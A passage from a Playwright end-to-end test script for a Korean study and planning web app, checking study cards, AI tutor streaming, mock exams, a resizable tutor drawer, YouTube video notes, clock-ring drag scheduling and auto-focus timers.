        await hop("#/cim/study/s3c6/12", "#k-s3c6-12", 500);
        const ev = await p.evaluate(() => { const k = document.querySelector("#k-s3c6-12"), e = k.querySelector(".c-easy"), d = k.querySelector("details.c-orig"); return { lines: e ? e.querySelectorAll(".c-easy-l li").length : 0, pts: e ? e.querySelectorAll(".c-easy-pt li").length : 0, page: k.querySelector(".c-page")?.textContent || "", first: !!(e && d && e.compareDocumentPosition(d) & Node.DOCUMENT_POSITION_FOLLOWING), closed: d ? !d.open : false }; });
        await shotE("card");
        let calls = 0, asked2 = null;
        await p.route("**/api/apps/cim/ask", (rt) => { calls++; asked2 = JSON.parse(rt.request().postData() || "{}"); rt.fulfill({ status: 200, contentType: "text/event-stream", body: `data: ${JSON.stringify({ type: "delta", text: "자세히" })}\n\ndata: ${JSON.stringify({ type: "end", text: "자세히 말하면 이래요 [1].", sources: [] })}\n\n` }); });
        await p.click(".c-v [data-ai-open]"); await sleep(300);
        const t0 = Date.now(); await p.click('#c-ai [data-ppc-quick="쉽게 설명해줘"]');
        await p.waitForSelector("[data-ppc-more]", { timeout: 2000 }).catch(() => {});
        const instMs = Date.now() - t0, inst = await p.evaluate(() => ({ li: document.querySelectorAll("#c-ai .ppc-msg.assistant li").length, more: !!document.querySelector("[data-ppc-more]") }));
        await shotE("instant");
        const calls0 = calls;
        await p.click("[data-ppc-more]"); await sleep(700);
        await p.unroute("**/api/apps/cim/ask");
        // 진짜 서버: 답이 글자 조각(delta) 여러 번으로 오고, 첫 조각이 끝(end)보다 먼저 와요
        const stream = await p.evaluate(async () => {
          const t = performance.now(); let first = null, deltas = 0, end = null, buf = "";
          const r = await fetch("/api/apps/cim/ask", { method: "POST", headers: { "content-type": "application/json", "x-trio": "1" }, body: JSON.stringify({ context: { kind: "card", key: "s3c6-12", chapter: "3과목 6장", title: "듀레이션", body: "듀레이션은 채권 현금흐름을 회수하는 데 걸리는 가중평균 기간이다." }, messages: [{ role: "user", content: "쉽게 설명해줘" }] }) });
          const rd = r.body.getReader(), dec = new TextDecoder();
          for (;;) { const { value, done } = await rd.read(); if (done) break; buf += dec.decode(value, { stream: true }); let i; while ((i = buf.indexOf("\n\n")) >= 0) { const l = buf.slice(0, i); buf = buf.slice(i + 2); if (!l.startsWith("data: ")) continue; const e = JSON.parse(l.slice(6)); if (e.type === "delta") { deltas++; if (first == null) first = performance.now() - t; } if (e.type === "end") end = performance.now() - t; } }
          return { status: r.status, first: Math.round(first ?? -1), end: Math.round(end ?? -1), deltas };
        });
        await p.click("#c-ai [data-tut-x]");
        ok(bookOk && qOk && cont === `#/cim/study/${nextK.replace("-", "/")}` && /교재 \d+쪽/.test(pgs) && ev.lines >= 3 && ev.lines <= 5 && ev.pts >= 1 && /^교재 \d+쪽$/.test(ev.page) && ev.first && ev.closed && inst.li >= 3 && inst.more && calls0 === 0 && instMs < 1000 && calls === 1 && /더 자세히/.test(asked2?.messages?.at(-1)?.content || "") && asked2?.context?.easy?.lines?.length >= 3 && stream.status === 200 && stream.deltas > 1 && stream.first >= 0 && stream.first < stream.end && !errs.length,
          `${tv} · CIM 교재 순서 · 쉽게 보기 — 오늘 카드 ${tc.slice(0, 3).join(",")}… (문제도 그 카드 ${qOk}) · 이어 읽기 ${cont} · 오늘 ${pgs} · 카드 쉽게 ${ev.lines}줄 · 포인트 ${ev.pts} · ${ev.page} · 원문 접힘 ${ev.closed} · 빠른 질문 바로 ${instMs}ms (AI 호출 ${calls0}) → 더 자세히 호출 ${calls} · 스트림 첫 글자 ${stream.first}ms / 끝 ${stream.end}ms (${stream.deltas}조각)${errs.length ? " — " + errs[0] : ""}`);
      }
      errs = [];
      await hop("#/cim/study/figs", ".c-figs .cf-svg", 500);
      const f0 = await p.evaluate(() => ({ n: document.querySelectorAll(".c-figs > li").length, cap: document.querySelector("#fig-bond .cf-cap")?.textContent }));
      await p.click('#fig-bond [data-s="1"]'); await sleep(120);
      await p.click('#fig-opt [data-pre="스트래들 매수"]'); await sleep(120);
      const f1 = await p.evaluate(() => ({ cap: document.querySelector("#fig-bond .cf-cap")?.textContent, opt: document.querySelector("#fig-opt .cf-read")?.textContent || "" }));
      ok(f0.n === 10 && f1.cap !== f0.cap && /손익분기 90, 110/.test(f1.opt) && !(await over()) && !errs.length, `${tv} · CIM 그림 — ${f0.n}개 · 단계 넘김 ${f1.cap !== f0.cap} · 스트래들 "${f1.opt}"${errs.length ? " — " + errs[0] : ""}`);
      // 시험: 네 줄 · 장별 문제(키보드 · 서버 저장)
      errs = [];
      await hop("#/cim/exam", ".c-big", 300);
      const big = await p.$$eval(".c-exam .c-big b", (e) => e.map((x) => x.textContent).join());
      await hop("#/cim/exam/ch/s2c3/10", ".c-opt", 400);
      await p.keyboard.press("1"); await sleep(150); await p.keyboard.press("Enter"); await sleep(150); await p.click(".c-opt"); await until(async () => Object.keys((await (await ctx.request.get(BASE + "/api/apps/cim/state", { headers: H })).json()).data?.ans || {}).filter((k) => k.startsWith("s2c3-")).length === 2, 5000);
      const sq = await (await ctx.request.get(BASE + "/api/apps/cim/state", { headers: H })).json();
      const nAns = Object.keys(sq.data?.ans || {}).filter((k) => k.startsWith("s2c3-")).length;
      await p.reload(); await settle(2200); await hop("#/cim/exam/quiz", "#c-ch", 300);
      const seen = await p.evaluate(() => document.querySelector('#c-ch option[value="s2c3"]')?.textContent || "");
      ok(big === "오답 다시 풀기,문제 풀기,실전 CBT 15회,모의고사,숫자 외우기" && nAns === 2 && /\(2\/\d+\)/.test(seen) && !(await over()) && !errs.length, `${tv} · CIM 시험 — [${big}] · 서버 저장 ${nAns}개 · 새로 고침 뒤 "${seen}"${errs.length ? " — " + errs[0] : ""}`);
      errs = [];
      p.once("dialog", (d) => d.accept());
      await hop("#/cim/exam/mock", "#cm-go", 200); await p.click("#cm-go"); await p.waitForSelector(".cm-run .c-opt", { timeout: 30000 }).catch(() => {}); await sleep(300);
      await p.click(".cm-run .c-opt"); await sleep(200);
      const m0 = await p.evaluate(() => ({ t: document.querySelector("#cm-tm")?.textContent || "", ans: document.querySelector(".cm-ans b")?.textContent, grid: document.querySelectorAll(".cm-grid button").length }));
      await p.click("#cm-sub"); await p.waitForSelector(".cm-res", { timeout: 8000 }).catch(() => {}); await sleep(800);
      const m1 = await p.evaluate(() => ({ subj: document.querySelectorAll(".cm-res .c-subj > div").length, wrong: document.querySelectorAll(".cm-w").length }));
      const sm = await (await ctx.request.get(BASE + "/api/apps/cim/state", { headers: H })).json();
      ok(/^1[01]\d:\d\d$/.test(m0.t) && m0.ans === "1" && m0.grid === 100 && m1.subj === 3 && m1.wrong >= 99 && sm.data.run === null && sm.data.mocks.length === 1 && !(await over()) && !errs.length, `${tv} · CIM 모의고사 — 타이머 ${m0.t} · 답 ${m0.ans} · 지도 ${m0.grid} · 제출 → 과목 ${m1.subj} · 해설 ${m1.wrong} · 서버 기록 ${sm.data.mocks.length}회${errs.length ? " — " + errs[0] : ""}`);
      errs = [];
      await hop("#/cim/exam/cards", "#ct-card", 200); await p.click("#ct-card"); await sleep(100);
      const tb = await p.evaluate(() => ({ rows: document.querySelectorAll(".c-tbl tr").length, back: document.querySelector("#ct-card").classList.contains("back") }));
      ok(tb.rows === 21 && tb.back && !(await over()) && !errs.length, `${tv} · CIM 숫자 외우기 — ${tb.rows}줄 · 뒤집기 ${tb.back}${errs.length ? " — " + errs[0] : ""}`);
      // 옛 주소는 새 주소로
      const R = [];
      for (const [from, to] of [["#/cim/book/s3c7/12", "#/cim/study/s3c7/12"], ["#/cim/quiz/ch/s2c3/10", "#/cim/exam/ch/s2c3/10"], ["#/cim/mock", "#/cim/exam/mock"], ["#/cim/table", "#/cim/exam/cards"], ["#/cim/figs", "#/cim/study/figs"]]) { await hop(from, null, 800); if ((await p.evaluate(() => location.hash)) !== to) R.push(from); }
      ok(!R.length, `${tv} · CIM 옛 주소 → 새 주소${R.length ? " — 안 바뀜: " + R.join(", ") : ""}`);
      // 보던 곳 그대로 — 카드를 읽다 Plan 에 갔다가 CIM 을 누르면 그 카드 · 그 스크롤로, 한 번 더 누르면 공부 목록으로
      errs = [];
      await hop("#/cim/study/s3c7/12", "#k-s3c7-12", 800);
      await p.evaluate(() => document.querySelector("#main").scrollTo(0, 400)); await sleep(500);
      const top0 = await p.evaluate(() => Math.round(document.querySelector("#main").scrollTop));
      await dockGo("calendar"); await until(() => p.evaluate(() => location.hash.startsWith("#/calendar") && !!document.querySelector("#main > .host-calendar")), 5000); await sleep(300);
      await dockGo("cim"); await until(() => p.evaluate((t) => location.hash === "#/cim/study/s3c7/12" && Math.abs(document.querySelector("#main").scrollTop - t) < 60, top0), 5000);
      const back = await p.evaluate(() => ({ h: location.hash, top: Math.round(document.querySelector("#main").scrollTop) }));
      await dockGo("cim"); await until(() => p.evaluate(() => location.hash === "#/cim/study"), 4000);
      const up = await p.evaluate(() => location.hash);
      ok(back.h === "#/cim/study/s3c7/12" && top0 > 100 && Math.abs(back.top - top0) < 60 && up === "#/cim/study" && !errs.length, `${tv} · CIM 보던 곳 그대로 — ${back.h} · 스크롤 ${top0}→${back.top} · 한 번 더 → ${up}${errs.length ? " — " + errs[0] : ""}`);
      await p.evaluate(() => { localStorage.removeItem("trio-dock-last"); localStorage.removeItem("cim-ai-open"); localStorage.removeItem("cim-ai-size"); Object.keys(localStorage).filter((k) => k.startsWith("cim-intro:")).forEach((k) => localStorage.removeItem(k)); });
      await p.goto("about:blank"); const sl = await (await ctx.request.get(BASE + "/api/apps/cim/state", { headers: H })).json(); await ctx.request.put(BASE + "/api/apps/cim/state", { headers: H, data: { data: { v: 2 }, at: sl.updated_at } }).catch(() => {}); // 폰 차례도 빈 기록에서 (같은 임시 계정)
    }

    });
    // ---------- 공부 튜터 서랍 하나 (2026-11-17) — CIM 과 SW 과정에서 작게 · 보통 · 크게 · 끌기 · 화살표 키 · Esc 가 똑같이, 폰은 아래에서 올라오는 판 ----------
    await sec("tutor-drawer", async () => {
    {
      errs = [];
      const phone = w <= 760;
      const KEYS = ["cim-ai-size", "cim-ai-open", "sw-ai-size", "sw-ai-open"];
      const measure = async (url, ready, aside, opener, sizeKey) => {
        await p.evaluate((ks) => ks.forEach((k) => localStorage.removeItem(k)), KEYS);
        await go(url, 1500); await p.waitForSelector(ready, { timeout: 10000 }).catch(() => {}); await sleep(300);
        await p.evaluate(() => { const i = document.querySelector("#c-intro"); if (i && !i.hidden) i.hidden = true; }); // CIM 처음 안내는 이 검사와 상관없어요
        await p.click(opener); await sleep(300);
        const box = () => p.evaluate((s) => { const el = document.querySelector(s); if (!el || el.hidden) return null; const r = el.getBoundingClientRect(); return { w: Math.round(r.width), h: Math.round(r.height), l: Math.round(r.left), r: Math.round(innerWidth - r.right), b: Math.round(innerHeight - r.bottom) }; }, aside);
        const o = { m0: await box() };
        for (const k of ["s", "l", "m"]) { await p.click(`${aside} [data-sz="${k}"]`); await sleep(150); o[k] = await box(); }
        const grip = `${aside} [role="separator"]`;
        const g = await p.$eval(grip, (e) => { const r = e.getBoundingClientRect(); return { x: r.left + r.width / 2, y: r.top + r.height / 2 }; });
        await p.mouse.move(g.x, g.y); await p.mouse.down(); await p.mouse.move(phone ? g.x : g.x - 100, phone ? g.y - 100 : g.y, { steps: 6 }); await p.mouse.up(); await sleep(150);
        o.drag = await box();
        await p.focus(grip); await p.keyboard.press(phone ? "ArrowUp" : "ArrowLeft"); await sleep(150);
        o.key = await box();
        o.saved = await p.evaluate((k) => JSON.parse(localStorage.getItem(k) || "null"), sizeKey);
        await p.keyboard.press("Escape"); await sleep(150);
        o.closed = !(await box());
        return o;
      };
      const cim = await measure("#/cim/study/s3c6/12", "#k-s3c6-12", "#c-ai", ".c-shead [data-ai-open]", "cim-ai-size");
      const sw = await measure("#/sw/vg/vg-embeddings/c06", "#dv-read h1", "#bk-ai", "#bk-ai-open", "sw-ai-size");
      await p.evaluate((ks) => ks.forEach((k) => localStorage.removeItem(k)), KEYS);
      const dim = phone ? "h" : "w", seq = (o) => ["m0", "s", "m", "l", "drag", "key"].map((k) => o[k]?.[dim] ?? "x").join("/");
      const sheet = (o) => !phone || ["s", "m", "l"].every((k) => o[k] && o[k].l === 8 && o[k].r === 8 && o[k].b === 8); // 폰: 양옆 · 아래 8px 판
      const vh = await p.evaluate(() => innerHeight), iw = await p.evaluate(() => innerWidth);
      const want = phone ? { s: Math.round(vh * 0.42), m: Math.round(vh * 0.62), l: Math.round(vh * 0.9) } : { s: 340, m: 440, l: Math.min(640, Math.max(320, iw - 360)) };
      const presets = (o) => ["s", "m", "l"].every((k) => Math.abs((o[k]?.[dim] ?? -99) - want[k]) <= 2) && o.m0?.[dim] === o.m?.[dim];
      const moved = (o) => o.drag?.[dim] > o.m?.[dim] + 60 && o.key?.[dim] > o.drag?.[dim] && o.saved?.k === "";
      ok(seq(cim) === seq(sw) && presets(cim) && presets(sw) && moved(cim) && moved(sw) && sheet(cim) && sheet(sw) && cim.closed && sw.closed && !errs.length,
        `${tv} · 튜터 서랍 같음 — ${dim} CIM ${seq(cim)} · SW ${seq(sw)} (기대 작게 ${want.s} · 보통 ${want.m} · 크게 ${want.l}) · 폰 판 ${sheet(cim)}/${sheet(sw)} · Esc 닫힘 ${cim.closed}/${sw.closed}${errs.length ? " — " + errs[0] : ""}`);
    }

    });
    // ---------- ⑭ 영상 노트 한 화면 — 맨 위 인용에 YouTube 영상이 있으면 왼쪽 영상 · 목차 · 접힌 스크립트, 오른쪽 정리 (2026-10-14) ----------
    await sec("video-note", async () => {
    {
      const V = "Am7IWP8IpEc", u = (t) => `https://youtu.be/${V}?t=${t}`, title = "영상 검사 " + tv;
      const body = `> 🎬 원본 영상: [YouTube](https://youtu.be/${V}) · 채널 **검사 채널** · 길이 1:00:00\n> 🖼 이미지: 영상 캡처 1장\n\n#영상정리\n\n## 한 줄 결론\n핵심 **한 줄**.\n\n## 짧은 요약\n_(없음)_\n\n## 목차\n- 1. 첫째\n\n## 정리 본문\n_각 항목 끝의 ⏱ 표시는 그 말이 나온 영상 위치예요._\n\n### 1. 첫째 [⏱0:00](${u(0)})\n![영상 캡처 0:05](/icons/icon-192.png)\n[▶ 0:05 에서 보기](${u(5)})\n- **요점** [⏱0:30](${u(30)})\n#### 1.1. 둘째 [⏱1:00](${u(60)})\n- 설명 [⏱1:30](${u(90)})\n\n## 원문\n- [[${title} · 원문 스크립트]] — 자막 전체\n`;
      const mkN = async (data) => (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data })).json()).note;
      const sum = await mkN({ title, body });
      const scr = await mkN({ title: title + " · 원문 스크립트", parent_id: sum.id, body: `> 🎬 [검사 영상](https://www.youtube.com/watch?v=${V}) 의 자막 전체예요. 정리본: [[${title}]]\n\n` + [0, 30, 60, 90].map((t) => `[${Math.floor(t / 60)}:${String(t % 60).padStart(2, "0")}](${u(t)}) line ${t} >> next speaker`).join("\n\n") });
      const mineErr = () => errs.filter((e) => !/youtube|ytimg|googlevideo|doubleclick|ERR_BLOCKED|Permissions-Policy|third-party/i.test(e)); // YouTube 안쪽 경고는 빼요
      errs = [];
      await go("#/notes/" + sum.id, 2200);
      const a = await p.evaluate(() => ({ h: document.querySelectorAll(".vn-main h3, .vn-main h4").length, ts: document.querySelectorAll(".vn-main .vn-ts").length, shot: document.querySelectorAll(".vn-main .vn-shot").length, lead: !!document.querySelector(".vn-lead"), gone: !/없음|목차|원문 스크립트/.test(document.querySelector(".vn-main")?.textContent || "-"), toc: document.querySelectorAll(".vn-toc-l button").length, lines: document.querySelectorAll(".vn-side .vn-lines li").length, over: document.documentElement.scrollWidth > innerWidth + 1 }));
      await p.click(".vn-script summary"); await sleep(200);
      await p.click(".vn-side .vn-lines li:nth-child(2)"); await sleep(400);
      const pl = await p.evaluate(() => ({ playing: !!document.querySelector(".vn.playing"), player: !!document.querySelector(".vn-player .vn-yt, .vn-player iframe") }));
      const e1 = mineErr();
      ok(a.h === 2 && a.ts === 4 && a.shot === 1 && a.lead && a.gone && a.toc === 2 && a.lines === 4 && !a.over && pl.playing && pl.player && !e1.length, `${tv} · 영상 노트 — 제목 ${a.h} · 시간 ${a.ts} · 캡처 ${a.shot} · 목차 ${a.toc} · 스크립트 ${a.lines}줄 · 줄 누르면 앱 안 영상 ${pl.player} · 빈 칸 숨김 ${a.gone} · 가로 넘침 ${a.over}${e1.length ? " — " + e1[0] : ""}`);
      errs = [];
      await go("#/notes/" + scr.id, 2200);
      const b = await p.evaluate(() => ({ from: document.querySelector(".vn-from")?.textContent || "", open: !!document.querySelector(".vn-script[open]"), h: document.querySelectorAll(".vn-main h3").length }));
      const e2 = mineErr();
      ok(/정리/.test(b.from) && b.open && b.h === 1 && !e2.length, `${tv} · 스크립트 노트도 같은 화면 — 오른쪽 '${b.from}' · 스크립트 펼침 ${b.open}${e2.length ? " — " + e2[0] : ""}`);
      // 우클릭 Edit 로 고르면 영상 노트도 보기 대신 편집으로 (목록 · 그래프 모두 같은 길)
      if (w > 600) {
        await p.evaluate(async () => { for (const n of await caches.keys()) if (n.startsWith("dsm-api-")) await caches.delete(n); }).catch(() => {});
        await go("#/notes", 1800);
        const li = `#nl a[href="#/notes/${sum.id}"]`;
        await p.waitForSelector(li, { timeout: 8000 }).catch(() => {});
        await p.locator(li).click({ button: "right" }); await p.click('.cm [data-k="edit"]'); await sleep(1500);
        const ed = await p.evaluate(() => ({ vn: !!document.querySelector(".vn"), mode: document.querySelector('[data-mode][aria-selected="true"]')?.dataset.mode }));
        ok(!ed.vn && ed.mode === "block", `${tv} · 우클릭 Edit → 영상 노트도 편집 (${ed.mode})`);
      }
      // 첫 줄이 YouTube 주소뿐인 노트(공유 링크 ?si=)도 영상 노트 — 본문은 그대로, 시간 링크만 버튼으로
      const bare = await mkN({ title: "영상 주소 검사 " + tv, body: `[https://youtu.be/${V}?si=abc](https://youtu.be/${V}?si=abc)\n\n## 요약\n첫 이야기 [⏱0:10](${u(10)})\n\n## 내 생각\n좋았어요.` });
      errs = [];
      await go("#/notes/" + bare.id, 2000);
      const c = await p.evaluate(() => ({ vn: !!document.querySelector(".vn"), lilys: !!document.querySelector(".vn-lilys"), h2: document.querySelectorAll(".vn-main h2").length, ts: document.querySelectorAll(".vn-main .vn-ts").length, toc: document.querySelectorAll(".vn-toc-l button").length, link: !!document.querySelector('.vn-info a[target="_blank"]') }));
      const e3 = mineErr();
      ok(c.vn && !c.lilys && c.h2 === 2 && c.ts === 1 && c.toc === 2 && c.link && !e3.length, `${tv} · 주소만 있는 영상 노트 — 한 화면 ${c.vn} · 제목 ${c.h2} · 시간 ${c.ts} · 목차 ${c.toc}${e3.length ? " — " + e3[0] : ""}`);
      errs = [];
    }

    });
    // ---------- ⑭ 홈 오늘 링 끌기 — 하루 쪽 큰 시계 · 전체 쪽 오늘 링, 마우스 · 내 차트에서만 (2026-10-15) ----------
    await sec("home-ring", async () => {
    {
      errs = [];
      const day = await p.evaluate(() => { const d = new Date(); return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}-${String(d.getDate()).padStart(2, "0")}`; });
      const plansNow = async () => (await (await ctx.request.get(BASE + "/api/plans?periods=D:" + day, { headers: H })).json()).plans || [];
      // 링 띠 가운데(r=0.5)에서 m분 자리의 화면 좌표 (data-dial = 중심 · 띠 안쪽/바깥 반지름)
      const ringPt = (pg, m, r = 0.5) => pg.evaluate(([m, r]) => {
        const svg = document.querySelector(".pg-slide:not(.out) svg[data-dial]");
        const [cx, cy, ri, ro] = svg.dataset.dial.split(" ").map(Number), rr = ri + (ro - ri) * r, a = (m / 1440) * 2 * Math.PI - Math.PI / 2;
        const q = new DOMPoint(cx + rr * Math.cos(a), cy + rr * Math.sin(a)).matrixTransform(svg.getScreenCTM());
        return [q.x, q.y];
      }, [m, r]);
      const rd = () => p.evaluate(() => { const q = (c) => document.querySelector(".pg-slide:not(.out) .rd " + c)?.textContent || ""; return { cls: document.querySelector(".pg-slide:not(.out) .rd")?.getAttribute("class") || "", t1: q(".rd-t1"), big: q(".rd-big"), range: q(".rd-range"), sub: q(".rd-sub"), warn: q(".rd-warn"), pop: !!document.querySelector(".rd-pop"), hash: location.hash }; });
      const dragRing = async (from, to) => { await p.mouse.move(...await ringPt(p, from)); await p.mouse.down(); const st = to > from ? 5 : -5; for (let m = from + st; st > 0 ? m <= to : m >= to; m += st) await p.mouse.move(...await ringPt(p, m)); await sleep(60); };
      if (tv === "컴퓨터") {
        await p.evaluate(() => { localStorage.setItem("trio-home-page", "3"); localStorage.setItem("trio-guide-off", "1"); });
        await go("#/", 2500);
        await p.mouse.move(...await ringPt(p, 840)); await sleep(120);
        const hv = await rd();
        await dragRing(840, 925);
        const dg = await rd();
        await p.mouse.up(); await sleep(200);
        const up = await rd(), focused = await p.evaluate(() => !!document.activeElement?.closest?.(".rd-pop"));
        await p.keyboard.type("끌기 검사"); await p.keyboard.press("Enter"); await sleep(1500);
        const saved = (await plansNow()).find((x) => x.text === "끌기 검사"), after = await rd();
        ok(hv.cls.includes("hover") && hv.t1 === "14:00" && dg.big === "+85분" && dg.range === "14:00 → 15:25" && dg.sub === "1시간 25분" && up.pop && focused && saved?.start === "14:00" && saved?.mins === 85 && after.hash === "#/" && !after.pop,
          `${tv} · 하루 쪽 시계 끌기 — 선 ${hv.t1} · ${dg.big} · ${dg.range} · 이름 칸 ${up.pop}(입력 ${focused}) · 저장 ${saved ? saved.start + " " + saved.mins + "분" : "없음"} · 홈 그대로 ${after.hash}`);
        // 겹침 안내 + 이름 칸 Esc → 저장 안 됨 · 거꾸로 끌기 · 끄는 중 Esc → 놓아도 홈 그대로
        const n0 = (await plansNow()).length;
        await dragRing(900, 930); const ov = await rd(); await p.mouse.up(); await sleep(200);
        await p.keyboard.press("Escape"); await sleep(200);
        const esc1 = await rd(), n1 = (await plansNow()).length;
        await dragRing(720, 660); const back = await rd(); await p.keyboard.press("Escape"); await sleep(80);
        const esc2 = await rd(); await p.mouse.up(); await sleep(400);
        const esc3 = await rd();
        ok(/끌기 검사/.test(ov.warn) && !esc1.pop && n1 === n0 && back.range === "11:00 → 12:00" && back.big === "+60분" && !esc2.cls.includes("drag") && !esc3.pop && esc3.hash === "#/",
          `${tv} · 겹침 "${ov.warn}" · 이름 칸 Esc(저장 ${n1 - n0}) · 거꾸로 ${back.range} · 끄는 중 Esc → 홈 그대로 ${esc3.hash}`);
        // 끌지 않고 누르면 원래대로 하루 계획표
        await p.mouse.click(...await ringPt(p, 300)); await sleep(800);
        const clickHash = await p.evaluate(() => location.hash);
        ok(clickHash.startsWith("#/calendar/"), `${tv} · 링을 끌지 않고 누르면 원래대로 하루 계획표 (${clickHash})`);
        // 전체 쪽: 링 다섯 개 중 오늘 링에서만
        await p.evaluate(() => localStorage.setItem("trio-home-page", "0"));
        await go("#/", 2500);
        await p.mouse.move(...await ringPt(p, 180)); await sleep(120); const ah = await rd();
        await p.mouse.move(...await ringPt(p, 180, 1.9)); await sleep(120); const wk = await rd();
        await dragRing(300, 340); const ad = await rd(); await p.mouse.up(); await sleep(200);
        await p.keyboard.type("전체 쪽 끌기"); await p.keyboard.press("Enter"); await sleep(1500);
        const s2 = (await plansNow()).find((x) => x.text === "전체 쪽 끌기");
        ok(ah.cls.includes("hover") && ah.t1 === "03:00" && !wk.cls.includes("hover") && ad.big === "+40분" && s2?.start === "05:00" && s2?.mins === 40 && !errs.length,
          `${tv} · 전체 쪽 오늘 링 끌기 — 선 ${ah.t1} · 이번 주 링엔 선 없음 ${!wk.cls.includes("hover")} · ${ad.big} · 저장 ${s2 ? s2.start + " " + s2.mins + "분" : "없음"}${errs.length ? " — " + errs[0] : ""}`);
        // 친구 차트에선 선이 안 떠요
        await p.evaluate(() => document.querySelector('[data-who]:not([aria-selected="true"])')?.click()); await sleep(1500);
        await p.mouse.move(...await ringPt(p, 600)); await sleep(150);
        const fr = await rd();
        ok(!fr.cls.includes("hover"), `${tv} · 친구 차트엔 끌기 선이 안 떠요`);
        await p.evaluate(() => localStorage.removeItem("trio-home-page"));
      } else {
        // 폰(터치): 끌기 층이 생기지 않고, 누르면 원래대로 하루 계획표
        const tctx = await browser.newContext({ viewport: { width: w, height: h }, hasTouch: true, isMobile: true });
        await tctx.request.post(BASE + "/api/auth/login", { headers: H, data: { username: user } });
        await tctx.addInitScript(() => { try { localStorage.setItem("trio-home-page", "3"); localStorage.setItem("trio-guide-off", "1"); } catch {} });
        const tp = await tctx.newPage();
        await tp.goto(BASE + "/#/"); await sleep(2500);
        await tp.touchscreen.tap(...await ringPt(tp, 600)); await sleep(900);
        const t = await tp.evaluate(() => ({ layer: !!document.querySelector(".rd"), hash: location.hash }));
        ok(!t.layer && t.hash.startsWith("#/calendar/"), `${tv} · 터치로 링을 누르면 원래대로 하루 계획표 · 끌기 층 없음 ${!t.layer} (${t.hash})`);
        await tctx.close();
      }
    }

    });
    // ---------- ⑮ 하루 계획표 짧은 일정 — 맞닿으면 위아래로 · 붙어 있으면 그 칸만 늘어남 · 진짜 겹침은 나란히 (2026-10-15) ----------
    await sec("auto-focus", async () => {
      if (tv !== "컴퓨터") return;
      errs = [];
      const day = await p.evaluate(() => { const d = new Date(Date.now() + 6 * 864e5); return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}-${String(d.getDate()).padStart(2, "0")}`; });
      const plan = (await (await ctx.request.post(BASE + "/api/plans", { headers: H, data: { scope: "day", period: "D:" + day, text: "자동 집중 블록", start: "10:00", mins: 50 } })).json()).plan;
      await go("#/calendar/" + day, 2500);
      const blk = () => p.evaluate(() => { const b = [...document.querySelectorAll("#dp-grid [data-id]")].find((x) => x.querySelector("[data-edit]")?.textContent === "자동 집중 블록"); b?.scrollIntoView({ block: "center" }); const r = b?.getBoundingClientRect(); return r ? { x: r.left + r.width / 2, y: r.top + 12, tag: b.querySelector(".af-tag")?.textContent || "" } : null; });
      let b = await blk(); await sleep(300); b = await blk();
      await p.mouse.click(b.x, b.y, { button: "right" }); await sleep(250);
      await p.click(".cm-focus [data-fk=tog]"); await sleep(200);
      const inp = await p.$(".cm-focus input"); await inp.fill("30"); await inp.press("Enter"); await sleep(1200);
      const saved = (await (await ctx.request.get(BASE + "/api/plans?periods=D:" + day, { headers: H })).json()).plans.find((q) => q.id === plan.id)?.auto_focus;
      b = await blk();
      // 그 시각 신호(웹소켓과 같은 이벤트)가 오면 → 타이머 시작 + 오른쪽 위 배너
      await p.evaluate((id) => window.dispatchEvent(new CustomEvent("focus-live", { detail: { plan: { id, text: "자동 집중 블록", start: "10:00", mins: 30 } } })), plan.id);
      await sleep(600);
      const ban = await p.evaluate(() => { const x = document.querySelector("#af-stack .af-ban"); if (!x) return null; const r = x.getBoundingClientRect(); return { t: x.textContent, right: innerWidth - r.right, top: r.top }; });
      const island = await p.evaluate(() => document.querySelector("#timer-btn")?.textContent || "");
      await p.click("#af-stack .af-acts button"); await sleep(300); // 멈추기
      ok(saved === 30 && /자동 집중 30분/.test(b.tag) && ban && /집중 모드가 켜졌어요/.test(ban.t) && ban.right < 40 && ban.top < 60 && !errs.length,
        `${tv} · 자동 집중 — 우클릭 스위치 저장 ${saved} · 블록 표시 "${b.tag}" · 배너 ${ban ? `오른쪽 ${Math.round(ban.right)}px 위 ${Math.round(ban.top)}px` : "없음"} · 타이머 "${island.trim().slice(0, 20)}"${errs.length ? " — " + errs[0] : ""}`);
      await ctx.request.delete(BASE + "/api/plans/" + plan.id, { headers: H });
      // 다른 집중 중에 신호가 오면 → '다음 집중' 배너 · 지금 집중이 끝나는 대로 이어서 켜져요
      await p.evaluate(() => document.querySelectorAll("#af-stack .af-ban").forEach((x) => x.remove()));
      await p.evaluate(() => window.dispatchEvent(new CustomEvent("focus-live", { detail: { plan: { id: "e2e-af-first", text: "먼저 집중", start: "10:00", mins: 25 } } }))); await sleep(600);
      await p.evaluate(() => window.dispatchEvent(new CustomEvent("focus-live", { detail: { plan: { id: "e2e-af-next", text: "다음 블록", start: "10:30", mins: 20 } } }))); await sleep(600);
      const q1 = await p.evaluate(() => ({ ban: [...document.querySelectorAll("#af-stack .af-ban")].map((x) => x.textContent).join(" | "), title: document.title }));
      await p.evaluate(() => { const x = [...document.querySelectorAll("#af-stack .af-ban")].find((b) => /집중 모드가 켜졌어요/.test(b.textContent)); x?.querySelector(".af-acts button")?.click(); }); // 먼저 집중 멈추기
      await sleep(1800);
      const q2 = await p.evaluate(() => ({ ban: [...document.querySelectorAll("#af-stack .af-ban")].map((x) => x.textContent).join(" | "), title: document.title }));
      await p.evaluate(() => { const x = [...document.querySelectorAll("#af-stack .af-ban")].find((b) => /다음 블록/.test(b.textContent) && /켜졌어요/.test(b.textContent)); x?.querySelector(".af-acts button")?.click(); }); await sleep(300);
      ok(/다음 집중 시간이에요/.test(q1.ban) && /다음 블록/.test(q1.ban) && /집중 중/.test(q1.title) && /집중 모드가 켜졌어요[^|]*다음 블록/.test(q2.ban) && /집중 중/.test(q2.title) && !errs.length,
        `${tv} · 자동 집중 — 다른 집중 중이면 기다렸다가 끝나는 대로 켜짐 ${JSON.stringify({ q1: q1.ban.slice(0, 80), q2: q2.ban.slice(0, 120) })}${errs.length ? " — " + errs[0] : ""}`);
      // 늦게 켜도 남은 만큼: 5분 전에 시작한 30분 자동 집중 → (켜는 순간 서버 알람이든, 앱을 열 때 따라잡기든) 남은 25분쯤으로 켜져요
      const now = await p.evaluate(() => { const d = new Date(Date.now() - 5 * 60e3); return { day: `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}-${String(d.getDate()).padStart(2, "0")}`, hm: `${String(d.getHours()).padStart(2, "0")}:${String(d.getMinutes()).padStart(2, "0")}` }; });
